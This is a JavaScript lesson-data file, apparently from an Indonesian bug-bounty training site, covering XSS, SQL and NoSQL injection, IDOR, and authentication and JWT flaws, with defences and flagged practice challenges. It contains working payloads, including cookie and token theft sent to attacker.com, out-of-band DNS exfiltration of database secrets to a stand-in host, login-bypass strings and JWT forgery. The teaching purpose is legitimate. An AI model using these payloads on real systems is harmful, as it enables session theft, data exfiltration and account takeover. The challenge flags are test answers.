export const vulnsA = [
  {
    id: 'xss',
    group: 'Kerentanan Web (OWASP)',
    icon: '💉',
    navTitle: 'XSS',
    title: 'Cross-Site Scripting (XSS)',
    subtitle: 'Menyuntikkan JavaScript ke halaman yang dieksekusi di browser korban.',
    level: 'menengah',
    blocks: [
      { type: 'p', text: 'XSS terjadi ketika aplikasi menampilkan input user ke halaman **tanpa sanitasi**, sehingga attacker bisa menyisipkan script yang dijalankan di browser korban. Dampaknya: mencuri session, keylogging, defacement, sampai account takeover.' },
      { type: 'h', text: 'Tiga jenis XSS' },
      { type: 'table', headers: ['Jenis', 'Cara kerja', 'Dampak'], rows: [
        ['Reflected', 'Payload di URL/parameter, langsung dipantulkan di response', 'Butuh korban klik link berbahaya'],
        ['Stored', 'Payload disimpan di DB (komentar, profil), tampil ke semua', 'Paling berbahaya — mengenai banyak korban'],
        ['DOM-based', 'JavaScript client memproses input tanpa aman', 'Tidak selalu terlihat di response server'],
      ]},
      { type: 'h', text: 'Cara mendeteksi' },
      { type: 'p', text: 'Sisipkan penanda unik di setiap titik input, lalu cek apakah muncul mentah di response. Mulai dari yang tidak berbahaya:' },
      { type: 'code', lang: 'text', code: `# 1. Penanda unik untuk lihat di mana input muncul\nbughunter1337\n\n# 2. Cek apakah karakter spesial di-escape atau tidak\n<>"'{{7*7}}\n\n# 3. Kalau < dan > tidak di-escape, coba payload nyata:\n<script>alert(document.domain)</script>\n<img src=x onerror=alert(document.domain)>\n<svg onload=alert(document.domain)>` },
      { type: 'callout', variant: 'tip', text: 'Pakai `alert(document.domain)` bukan `alert(1)`. Ini membuktikan script berjalan di origin target yang benar (penting untuk report), dan menghindari kebingungan saat menguji beberapa domain.' },
      { type: 'h', text: 'Bypass filter umum' },
      { type: 'p', text: 'Aplikasi sering memfilter kata `script` atau `<`. Attacker melewatinya dengan kreativitas:' },
      { type: 'code', lang: 'html', code: `<!-- Kalau "script" difilter, pakai event handler tag lain -->\n<img src=x onerror=alert(1)>\n<body onload=alert(1)>\n<input autofocus onfocus=alert(1)>\n\n<!-- Kalau kurung/quote difilter, coba variasi encoding & case -->\n<sCrIpT>alert(1)</sCrIpT>\n<svg/onload=alert&#40;1&#41;>\n\n<!-- Kalau masuk di dalam atribut, keluar dulu dari atributnya -->\n"><script>alert(1)</script>\n' onmouseover='alert(1)` },
      { type: 'h', text: 'Konteks adalah segalanya' },
      { type: 'p', text: 'Payload yang berhasil tergantung **di mana** input kamu mendarat di HTML:' },
      { type: 'list', items: [
        'Di dalam body HTML → `<script>` atau tag dengan event handler.',
        'Di dalam atribut (`value="INPUT"`) → keluar dulu: `"><svg onload=...>`.',
        'Di dalam blok `<script>` JavaScript → tutup string & statement: `\';alert(1)//`.',
        'Di dalam URL/href → `javascript:alert(1)`.',
      ]},
      { type: 'divider' },
      { type: 'h', text: 'DOM-based XSS mendalam (source → sink)' },
      { type: 'p', text: 'DOM XSS berbeda: payload **tidak pernah menyentuh server**. JavaScript di client mengambil data dari sebuah **source** (yang bisa attacker kontrol) lalu mengalirkannya ke sebuah **sink** (fungsi yang mengeksekusi HTML/JS) tanpa sanitasi. Karena tak muncul di response HTML, WAF dan scanner server-side sering buta — kamu harus membacanya langsung di kode JavaScript.' },
      { type: 'table', headers: ['Source (input attacker)', 'Sink (tempat eksekusi)'], rows: [
        ['`location.hash` / `.search` / `.href`', '`element.innerHTML` / `outerHTML`'],
        ['`document.referrer`', '`document.write()`'],
        ['`window.name`', '`eval()` / `setTimeout(str)` / `Function()`'],
        ['`postMessage` (`event.data`)', '`element.insertAdjacentHTML`'],
        ['`localStorage` / parameter URL', 'jQuery `$(html)` / `.html()`'],
      ]},
      { type: 'code', lang: 'javascript', code: `// Pola rentan klasik — mengambil dari URL lalu menulis ke DOM:
var q = location.hash.slice(1);                 // SOURCE: #...
document.getElementById('out').innerHTML = q;   // SINK

// Serang dengan mengisi source-nya lewat URL:
// https://target.com/#<img src=x onerror=alert(document.domain)>

// Cara menemukannya: DevTools -> Sources, cari sink berbahaya
// (innerHTML, eval, document.write) lalu telusuri MUNDUR ke source-nya.` },
      { type: 'callout', variant: 'tip', text: 'Pakai **DOM Invader** (bawaan browser Burp) — ia otomatis melacak aliran source → sink dan menandai DOM XSS yang sulit ditemukan manual. Untuk cek cepat, ketik penanda unik di URL lalu cari kemunculannya di DOM lewat DevTools.' },

      { type: 'h', text: 'Blind XSS (menyerang yang tak terlihat)' },
      { type: 'p', text: 'Blind XSS adalah **stored XSS yang eksekusinya terjadi di tempat yang tak kamu lihat** — panel admin, dashboard support, viewer log, sistem internal. Kamu menanam payload di field seperti nama, User-Agent, atau alamat, lalu payload menyala saat *staff* membukanya. Karena eksekusinya asinkron, payload harus "menelepon pulang" ke server yang kamu kontrol.' },
      { type: 'code', lang: 'html', code: `<!-- Payload memanggil balik ke listener-mu saat dieksekusi di mana pun -->
<script src="https://TENANT.xss.ht"></script>          <!-- XSS Hunter -->
"><script src=//kamu.oast.pro></script>                <!-- interactsh -->

<!-- Sebar di input yang kemungkinan dibaca staff/back-office: -->
# Nama profil, alamat, User-Agent, Referer, kolom feedback,
# nama file upload, field "catatan" pesanan.
# Saat callback masuk kamu tahu: DI MANA payload jalan + cookie/DOM-nya.` },
      { type: 'callout', variant: 'tip', text: 'Gunakan listener seperti **interactsh**, **Burp Collaborator**, atau **XSS Hunter**. Catatan: layanan publik lama `xsshunter.com` (domain `*.xss.ht`) sudah pensiun sejak 2023 — sekarang pakai **XSS Hunter Express** yang di-self-host atau versi hosted dari Truffle Security. Blind XSS bernilai tinggi karena membuktikan XSS di sistem internal berhak-akses-tinggi — sering berujung takeover akun admin. Tebar luas; callback bisa datang berhari-hari kemudian.' },

      { type: 'h', text: 'Payload polyglot (satu payload, banyak konteks)' },
      { type: 'p', text: 'Saat kamu belum tahu persis di konteks mana input mendarat, polyglot dirancang agar "meledak" di banyak konteks sekaligus (atribut, tag, komentar, blok JS). Berguna untuk penyapuan cepat sebelum menyusun payload yang presisi.' },
      { type: 'code', lang: 'html', code: `'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext></|><plaintext/onmouseover=prompt(1)><script>prompt(1)</script>` },

      { type: 'h', text: 'Membuktikan dampak nyata' },
      { type: 'p', text: 'Report XSS lemah kalau cuma `alert(1)`. Perkuat dengan menunjukkan dampak: mencuri cookie (jika bukan HttpOnly), mencuri token dari localStorage, atau melakukan aksi atas nama korban.' },
      { type: 'code', lang: 'javascript', code: `// PoC mencuri session — jalankan HANYA di lab/akun uji sendiri\n// Menunjukkan dampak: session korban terkirim ke server attacker\nnew Image().src='https://attacker.com/c?'+document.cookie;\n\n// Kalau HttpOnly aktif, cookie aman. Coba ambil token dari localStorage:\nfetch('https://attacker.com/c?t='+localStorage.getItem('authToken'));` },
      { type: 'callout', variant: 'warn', text: 'Untuk report ke program bounty, tunjukkan PoC ke *akun/domain uji milikmu sendiri*, bukan mengumpulkan data user asli. Buktikan kemampuan, bukan mengeksploitasi orang.' },
      { type: 'callout', variant: 'warn', text: 'Soal severity: **self-XSS** (payload hanya jalan di akun/DOM sendiri dan butuh korban menempelkannya sendiri) hampir selalu ditolak sebagai *informational*. Yang dibayar adalah reflected/stored XSS yang mengenai user lain. Naikkan nilai laporan dengan konteks: XSS di halaman ter-autentikasi + cookie non-`HttpOnly` = jalur account takeover yang jelas.' },
      { type: 'h', text: 'Pertahanan (biar kamu paham cara memberi rekomendasi)' },
      { type: 'list', items: [
        '**Output encoding** sesuai konteks (HTML entity encode) — pertahanan utama.',
        '**Content-Security-Policy (CSP)** — membatasi sumber script yang boleh jalan.',
        'Framework modern (React, Vue) meng-escape otomatis — kecuali `dangerouslySetInnerHTML` / `v-html`.',
        'Cookie `HttpOnly` — mencegah pencurian session lewat JS.',
      ]},
      { type: 'h', text: 'Latihan — bypass sanitizer XSS' },
      { type: 'challenge', challenge: {
        kind: 'xss',
        id: 'ch-xss-vulnsa',
        diff: 'menengah',
        title: 'Bypass sanitizer yang hanya membuang <script>',
        prompt: 'Filter target hanya menghapus tag <script>. Buat payload yang tetap tereksekusi di browser korban.',
        hint: 'Event handler pada tag lain tidak butuh <script>: <img src=x onerror=alert(document.domain)> atau <svg onload=...>.',
        flag: 'BHA{xss_filter_bypass_event_handler}',
        explain: 'Membuang kata "script" bukan sanitasi. Vektor eksekusi tak terbatas: onerror, onload, onfocus, javascript:. Pertahanan sejati = output encoding sesuai konteks + CSP.',
      }},
    ],
  },
  {
    id: 'sqli',
    group: 'Kerentanan Web (OWASP)',
    icon: '🗃️',
    navTitle: 'SQL Injection',
    title: 'SQL Injection (SQLi)',
    subtitle: 'Memanipulasi query database lewat input yang tidak disanitasi.',
    level: 'mahir',
    blocks: [
      { type: 'p', text: 'SQLi terjadi ketika input user disambung langsung ke query SQL. Attacker bisa membaca seluruh database, melewati login, bahkan mengeksekusi perintah OS. Salah satu bug tertua tapi masih mematikan.' },
      { type: 'h', text: 'Kenapa terjadi' },
      { type: 'p', text: 'Kode yang rentan menyambung string mentah:' },
      { type: 'code', lang: 'javascript', code: `// RENTAN — input disambung langsung ke query\nconst q = "SELECT * FROM users WHERE email = '" + email + "'";\n\n// Kalau email = admin'--  maka query jadi:\n// SELECT * FROM users WHERE email = 'admin'--'\n// -- mengomentari sisa query, password check terlewati!` },
      { type: 'h', text: 'Mendeteksi SQLi' },
      { type: 'code', lang: 'sql', code: `-- 1. Kirim karakter kutip, cari error database\n'\n-- Kalau muncul SQL error (500 / pesan aneh) = kandidat kuat\n\n-- 2. Uji boolean: apakah respons berubah?\n' AND '1'='1     -- kondisi benar → hasil normal\n' AND '1'='2     -- kondisi salah → hasil beda/kosong\n\n-- 3. Bypass login klasik\n' OR '1'='1'--\nadmin'--` },
      { type: 'h', text: 'Jenis-jenis SQLi' },
      { type: 'table', headers: ['Jenis', 'Kapan dipakai'], rows: [
        ['Error-based', 'Server menampilkan pesan error DB — bocorkan data lewat error'],
        ['Union-based', 'Hasil query tampil di halaman — gabung query kamu dengan UNION'],
        ['Boolean-blind', 'Tak ada output/error, tapi respons berbeda benar/salah'],
        ['Time-based blind', 'Tak ada perbedaan terlihat — pakai delay waktu sebagai sinyal'],
      ]},
      { type: 'h3', text: 'UNION-based (mengekstrak data)' },
      { type: 'code', lang: 'sql', code: `-- Langkah 1: cari jumlah kolom (naikkan sampai tidak error)\n' ORDER BY 1--\n' ORDER BY 2--\n' ORDER BY 3--   <- error di sini berarti ada 2 kolom\n\n-- Langkah 2: cari kolom yang tampil di halaman\n' UNION SELECT NULL, NULL--\n' UNION SELECT 'a', 'b'--\n\n-- Langkah 3: ekstrak data nyata\n' UNION SELECT username, password FROM users--\n' UNION SELECT table_name, NULL FROM information_schema.tables--` },
      { type: 'h3', text: 'Time-based blind (tanpa output sama sekali)' },
      { type: 'code', lang: 'sql', code: `-- Kalau respons melambat ~5 detik, kondisi benar → SQLi terkonfirmasi\n' AND (SELECT SLEEP(5))--                         -- MySQL\n'; SELECT pg_sleep(5)--                            -- PostgreSQL\n'; WAITFOR DELAY '0:0:5'--                          -- MSSQL\n\n-- Ekstrak data bit-per-bit dengan kondisi:\n' AND IF(SUBSTRING(version(),1,1)='8',SLEEP(5),0)--

-- Catatan: WAITFOR (MSSQL) & pg_sleep (PostgreSQL) umumnya perlu stacked
-- query (;) atau dibungkus subquery; SLEEP() MySQL bisa langsung di AND.` },
      { type: 'h', text: 'Ekstraksi blind yang efisien (binary search)' },
      { type: 'p', text: 'Menebak tiap karakter satu per satu (`=a`, `=b`, …) itu lambat. Percepat drastis dengan **pencarian biner** memakai perbandingan `>`: tiap request memangkas ruang tebakan separuh, jadi 1 karakter cukup ~7 request, bukan puluhan.' },
      { type: 'code', lang: 'sql', code: `-- Ambil kode ASCII karakter ke-1 password admin secara biner:
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1)) > 77 --
--   benar?  -> karakter ada di paruh atas (kode > 77)
--   salah?  -> paruh bawah. Ulangi mempersempit sampai nilai persisnya.

-- Blind boolean: "benar/salah" dibaca dari perbedaan respons.
-- Time-based: bungkus kondisi dengan IF(..., SLEEP(5), 0).
-- Praktiknya: serahkan iterasi membosankan ini ke sqlmap / skrip sendiri.` },

      { type: 'h', text: 'Out-of-band (OOB) exfiltration' },
      { type: 'p', text: 'Kalau blind tanpa perbedaan respons DAN tanpa timing yang andal (mis. di belakang firewall), paksa database **membuat koneksi keluar** ke server yang kamu kontrol (DNS/HTTP) dan selipkan data di subdomain. Sinyal ini menembus banyak batasan jaringan.' },
      { type: 'code', lang: 'sql', code: `-- MySQL (Windows) — memicu lookup DNS via UNC path:
' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT version()),'.kamu.oast.pro\\\\a')) --

-- MSSQL — DNS lookup yang membawa hasil query:
'; exec master..xp_dirtree '\\\\\\\\'+(SELECT TOP 1 password FROM users)+'.kamu.oast.pro\\\\a' --

-- Oracle — via resolusi DNS:
' || (SELECT UTL_INADDR.get_host_address((SELECT user FROM dual)||'.kamu.oast.pro') FROM dual) --

-- Data muncul sebagai subdomain di log DNS interactsh/Burp Collaborator-mu.` },

      { type: 'h', text: 'Second-order SQLi' },
      { type: 'p', text: 'Input berbahaya **disimpan** dulu tanpa langsung dieksekusi (mis. saat registrasi), lalu memicu injeksi ketika dipakai di query **lain** kemudian (mis. saat update profil). Karena titik masuk dan titik ledak berbeda, tool otomatis sering melewatkannya — uji dengan mendaftarkan username seperti `admin\'--` lalu memicu fitur yang memakainya kembali.' },

      { type: 'h', text: 'Otomasi dengan sqlmap' },
      { type: 'callout', variant: 'warn', text: 'Pahami SQLi manual dulu. sqlmap kuat tapi berisik & bisa merusak data kalau salah pakai. Di bounty, gunakan flag konservatif dan JANGAN pakai `--dump` seluruh tabel produksi.' },
      { type: 'code', lang: 'bash', code: `# Simpan request dari Burp ke file, lalu:\nsqlmap -r request.txt --batch --level 2 --risk 1\n\n# Kalau terkonfirmasi, cukup buktikan minimal (nama DB & 1 tabel):\nsqlmap -r request.txt --dbs\nsqlmap -r request.txt -D nama_db --tables\n# BERHENTI di sini untuk PoC. Jangan dump data user asli.` },
      { type: 'divider' },
      { type: 'h', text: 'NoSQL Injection (MongoDB dkk)' },
      { type: 'p', text: 'Database NoSQL (MongoDB) tidak memakai SQL, tapi tetap bisa diinjeksi lewat **operator query** bila input user masuk mentah ke filter. Umum di API modern yang menerima JSON. Alih-alih string, kita suntik objek operator seperti `$ne`, `$gt`, `$regex`.' },
      { type: 'code', lang: 'text', code: `# Bypass login — "password tidak sama dengan null" = selalu benar:
{"username": "admin", "password": {"$ne": null}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}

# Versi lewat query string (bracket notation):
username[$ne]=&password[$ne]=

# Ekstraksi buta dengan $regex (tebak karakter demi karakter):
{"username": "admin", "password": {"$regex": "^a"}}

# $where mengeksekusi JavaScript di server (bila diizinkan):
{"$where": "function(){var t=Date.now();while(Date.now()-t<5000);return true}"}  # time-based
# (sleep() tidak selalu tersedia di konteks $where; busy-loop lebih andal)` },
      { type: 'callout', variant: 'info', text: 'Kunci NoSQLi: aplikasi mem-parse body JSON lalu menyerahkan objeknya apa adanya ke query. Coba ubah nilai string biasa menjadi objek operator (`{"$ne":null}`). Sangat umum di stack Node/Express + Mongoose.' },
      { type: 'h', text: 'Pertahanan' },
      { type: 'list', items: [
        '**Parameterized queries / prepared statements** — solusi definitif. Data tidak pernah dianggap sebagai kode.',
        'ORM yang aman (tapi hati-hati fitur raw query).',
        'Prinsip least privilege pada akun DB aplikasi.',
        'Input validation & allowlist sebagai lapisan tambahan (bukan pengganti).',
      ]},
      { type: 'h', text: 'Latihan — auth bypass via SQLi' },
      { type: 'challenge', challenge: {
        kind: 'sqli',
        id: 'ch-sqli-vulnsa',
        diff: 'menengah',
        title: 'Login sebagai admin tanpa password',
        prompt: 'Form login menyambung input mentah ke query. Paksa masuk sebagai admin tanpa tahu password-nya.',
        hint: "Buat WHERE selalu benar lalu komentari sisanya: username admin'--  (atau  ' OR '1'='1).",
        flag: 'BHA{sql1_auth_bypass_tautolog1}',
        explain: "Query menyambung input mentah. Tautologi (OR 1=1) atau komentar (--) memaksa WHERE bernilai TRUE. Pertahanan: prepared statement / parameterized query.",
      }},
    ],
  },
  {
    id: 'idor',
    group: 'Kerentanan Web (OWASP)',
    icon: '🔓',
    navTitle: 'IDOR / Access Control',
    title: 'IDOR & Broken Access Control',
    subtitle: 'Mengakses data orang lain dengan mengubah sebuah ID. Bug termudah & terbanyak dibayar.',
    level: 'menengah',
    blocks: [
      { type: 'p', text: '**IDOR** (Insecure Direct Object Reference) terjadi ketika aplikasi memakai ID yang dikirim user untuk mengambil data, **tanpa mengecek apakah user berhak** atas data itu. Ganti `id=123` jadi `id=124`, dan kamu melihat data orang lain. Ini bagian dari kategori **Broken Access Control** — kerentanan #1 di OWASP Top 10.' },
      { type: 'callout', variant: 'tip', text: 'IDOR adalah favorit pemula: tidak butuh payload rumit, cuma logika. Sangat umum, sering bernilai tinggi (kebocoran data), dan mudah dijelaskan di report. Mulai berburu dari sini.' },
      { type: 'h', text: 'Contoh klasik' },
      { type: 'code', lang: 'http', code: `# Kamu login sebagai user 1002. Buka invoice-mu:\nGET /api/invoices/1002 HTTP/1.1\nCookie: session=punyaku\n\n# Coba ganti ID ke angka lain:\nGET /api/invoices/1003 HTTP/1.1\nCookie: session=punyaku\n\n# Kalau muncul invoice user 1003 -> IDOR! Kontrol akses jebol.` },
      { type: 'h', text: 'Di mana mencari IDOR' },
      { type: 'p', text: 'Cari identifier apa pun yang menunjuk ke sebuah objek dan bisa kamu ubah:' },
      { type: 'list', items: [
        'Path/parameter: `/user/123`, `?order_id=456`, `?file=doc_789.pdf`.',
        'Body JSON: `{"account_id": 123}`, `{"user": "budi"}`.',
        'Header custom: `X-User-Id: 123`.',
        'Field tersembunyi di form: `<input type=hidden name=uid value=123>`.',
      ]},
      { type: 'h', text: 'Metodologi menguji (pakai 2 akun)' },
      { type: 'olist', items: [
        'Buat **dua akun**: Akun A (attacker) dan Akun B (korban).',
        'Login sebagai B, catat semua ID milik B (order, pesan, file, dll).',
        'Login sebagai A, coba akses resource milik B pakai session A.',
        'Kalau berhasil membaca/mengubah data B → IDOR terkonfirmasi.',
        'Uji semua metode: baca (GET), ubah (PUT/PATCH), hapus (DELETE).',
      ]},
      { type: 'h', text: 'Variasi lanjutan' },
      { type: 'table', headers: ['Teknik', 'Penjelasan'], rows: [
        ['ID tebak-able', 'ID berurutan (1,2,3) — mudah dienumerasi massal'],
        ['UUID bocor', 'ID acak tapi ID korban bocor di endpoint lain'],
        ['Ganti method', 'GET diblok tapi PUT/DELETE lupa dicek'],
        ['Wrapped ID', 'ID di-encode base64/hex — decode, ubah, encode lagi'],
        ['Parameter pollution', 'Kirim `id=A&id=B` — server ambil yang salah'],
      ]},
      { type: 'h', text: 'Broken Access Control lebih luas' },
      { type: 'p', text: 'IDOR adalah satu bentuk. Bentuk lain dari kontrol akses yang jebol:' },
      { type: 'list', items: [
        '**Privilege escalation vertikal**: user biasa mengakses fungsi admin (`/admin/deleteUser`).',
        '**Function-level**: endpoint admin tidak mengecek role, cuma menyembunyikan tombolnya di UI.',
        '**Forced browsing**: akses `/admin` langsung walau tak ada link.',
        '**Mass assignment**: kirim `{"role":"admin"}` saat update profil — server mempercayainya.',
      ]},
      { type: 'callout', variant: 'danger', text: 'Saat membuktikan IDOR, akses **satu** record milik akun ujimu sendiri (Akun B) sebagai bukti. Jangan pernah men-enumerasi ribuan ID user asli — itu melewati batas riset menjadi pelanggaran data.' },
      { type: 'h', text: 'Pertahanan' },
      { type: 'list', items: [
        'Selalu cek otorisasi di **server**: "apakah user ini pemilik objek ini?" untuk SETIAP request.',
        'Jangan andalkan ID yang tak bisa ditebak (UUID) sebagai satu-satunya proteksi.',
        'Terapkan kontrol akses terpusat, bukan tersebar per-endpoint.',
      ]},
      { type: 'h', text: 'Latihan — baca akun orang lain (IDOR)' },
      { type: 'challenge', challenge: {
        kind: 'idor',
        id: 'ch-idor-vulnsa',
        diff: 'menengah',
        title: 'Akses data akun yang bukan milikmu',
        prompt: 'Kamu login sebagai Budi (#1002). Endpoint mengembalikan data akun berdasarkan id tanpa cek kepemilikan — baca akun lain.',
        youAre: { id: 1002, name: 'Budi' },
        records: {
          '1001': { id: 1001, name: 'Andi', email: 'andi@mail.local', saldo: 'Rp 1.200.000' },
          '1002': { id: 1002, name: 'Budi', email: 'budi@mail.local', saldo: 'Rp 500.000' },
          '1003': { id: 1003, name: 'Citra', email: 'citra@mail.local', saldo: 'Rp 8.400.000' },
        },
        hint: 'Ubah id ke nomor berdekatan — 1001 atau 1003 — lalu Send.',
        flag: 'BHA{idor_akun_orang_lain}',
        explain: 'Endpoint mengembalikan data berdasarkan id tanpa mengecek kepemilikan. Pertahanan: verifikasi objek.owner == current_user di server untuk SETIAP request.',
      }},
    ],
  },
  {
    id: 'auth',
    group: 'Kerentanan Web (OWASP)',
    icon: '🔑',
    navTitle: 'Auth & Session',
    title: 'Kelemahan Autentikasi & Session',
    subtitle: 'Membobol cara aplikasi mengenali siapa kamu.',
    level: 'menengah',
    blocks: [
      { type: 'p', text: 'Autentikasi = membuktikan identitas (login). Session management = mengingat identitas itu setelah login. Kegagalan di sini bisa berujung **account takeover** — mahkota dari semua bug.' },
      { type: 'h', text: 'Titik serang autentikasi' },
      { type: 'table', headers: ['Area', 'Yang diuji'], rows: [
        ['Login', 'Brute force, credential stuffing, user enumeration'],
        ['Registrasi', 'Ambil username orang, race condition'],
        ['Reset password', 'Token lemah, bocor host header, tak expire'],
        ['OTP / 2FA', 'Brute force kode, bypass langkah 2FA'],
        ['Session token', 'Prediktif, tak invalidate saat logout'],
        ['JWT', 'Signature tidak dicek, algoritma "none"'],
      ]},
      { type: 'h', text: 'User enumeration' },
      { type: 'p', text: 'Kalau login membalas "email tidak terdaftar" vs "password salah" secara berbeda, kamu bisa membedakan akun mana yang ada. Cek juga perbedaan **waktu respons** dan halaman reset password.' },
      { type: 'h', text: 'Kelemahan reset password (sering account takeover)' },
      { type: 'code', lang: 'http', code: `# Host Header Injection pada reset password:\n# Server membangun link reset dari Host header yang bisa kita kontrol\nPOST /forgot-password HTTP/1.1\nHost: attacker.com          <- diubah!\n\n{"email":"korban@mail.com"}\n\n# Kalau email reset korban berisi link ke attacker.com,\n# saat korban klik, token reset terkirim ke server kita = ATO.` },
      { type: 'list', items: [
        'Token reset **prediktif** (berurutan, timestamp, md5 email).',
        'Token **tidak expire** atau bisa dipakai ulang.',
        'Reset **tidak menginvalidasi** session lama.',
        'Response membocorkan token di body/redirect.',
      ]},
      { type: 'h', text: 'Kerentanan JWT' },
      { type: 'p', text: 'JWT terdiri dari `header.payload.signature` (base64). Kesalahan implementasi umum:' },
      { type: 'code', lang: 'text', code: `# 1. Algoritma "none" — ubah header jadi {"alg":"none"} dan hapus signature.\n#    Server yang buruk menerimanya tanpa verifikasi.\n\n# 2. Signature tidak diverifikasi sama sekali — ubah payload\n#    {"user":"budi","role":"user"} -> {"user":"budi","role":"admin"}\n\n# 3. Secret HMAC lemah — brute force secret lalu tanda tangani ulang\nhashcat -m 16500 jwt.txt wordlist.txt\n\n# 4. Kebingungan algoritma RS256 -> HS256 (pakai public key sebagai secret)` },
      { type: 'callout', variant: 'tip', text: 'Selalu decode JWT (jwt.io atau Burp) dan periksa klaimnya. Cari `role`, `admin`, `user_id`. Lalu uji: apakah server benar-benar memverifikasi signature? Ubah 1 huruf di payload dan lihat apakah tetap diterima.' },
      { type: 'h', text: 'Bypass 2FA / OTP' },
      { type: 'list', items: [
        'Kode OTP 4-6 digit **tanpa rate limit** → brute force (Intruder).',
        'Langkah 2FA bisa **dilewati** dengan langsung akses endpoint pasca-login.',
        'Response membocorkan apakah OTP benar (`"valid":false`) → oracle.',
        '**Race condition** pada verifikasi OTP.',
      ]},
      { type: 'h', text: 'Pertahanan' },
      { type: 'list', items: [
        'Pesan error login generik ("kredensial salah") untuk semua kasus.',
        'Rate limiting + akun terkunci sementara + CAPTCHA.',
        'Token reset acak kuat, single-use, expire cepat, tak bergantung Host header.',
        'Verifikasi signature JWT dengan algoritma yang di-pin di server.',
        'Invalidate semua session saat ganti/reset password.',
      ]},
      { type: 'h', text: 'Latihan — JWT alg:none privilege escalation' },
      { type: 'challenge', challenge: {
        kind: 'jwt',
        id: 'ch-auth-jwt',
        diff: 'menengah',
        title: 'Palsukan token menjadi admin tanpa secret',
        prompt: 'Server rentan menerima token dengan alg "none" tanpa memeriksa signature. Ubah token user menjadi admin.',
        token: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDAyIiwidXNlciI6ImJ1ZGkiLCJyb2xlIjoidXNlciJ9.c2lnbmF0dXJlX2R1bW15',
        hint: 'Set header {"alg":"none"} lalu ubah payload "role":"user" menjadi "role":"admin".',
        flag: 'BHA{jwt_alg_none_admin}',
        explain: 'Verifier rentan menerima alg:none tanpa memeriksa signature. Pertahanan: pin algoritma di server, tolak "none", selalu verifikasi signature.',
      }},
    ],
  },
]
